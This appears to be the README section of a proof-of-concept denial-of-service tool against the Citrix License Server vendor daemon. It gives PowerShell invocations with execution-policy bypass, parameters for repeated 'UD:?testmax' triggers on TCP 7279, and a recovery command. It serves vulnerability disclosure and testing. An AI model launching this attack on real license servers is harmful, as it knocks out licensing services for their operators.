# PoC

**Authorized testing only.** This sends a denial-of-service payload.

Requires Windows PowerShell 5.1+ and access to TCP 7279.

```powershell
# one transient trigger
powershell.exe -NoProfile -ExecutionPolicy Bypass `
  -File .\citrix_testmax_dos.ps1 `
  -Target 10.0.0.10 -Repeat 1 -Acknowledge

# persistent (default: 15 triggers, 1.5 s apart)
powershell.exe -NoProfile -ExecutionPolicy Bypass `
  -File .\citrix_testmax_dos.ps1 `
  -Target 10.0.0.10 -Acknowledge
```

`-Acknowledge` is required. Without it the script exits with code 3 and sends nothing.

| Option | Default | Meaning |
|---|---:|---|
| `-Target` | `127.0.0.1` | License Server |
| `-Port` | `7279` | Vendor-daemon port |
| `-Count` | `100000` | `UD:?testmax` count |
| `-Repeat` | `15` | Attempts |
| `-IntervalMs` | `1500` | Delay between attempts |

Recovery on the License Server:

```powershell
Restart-Service "Citrix Licensing"
```

See the [main README](../README.md) for affected/fixed versions and detection.
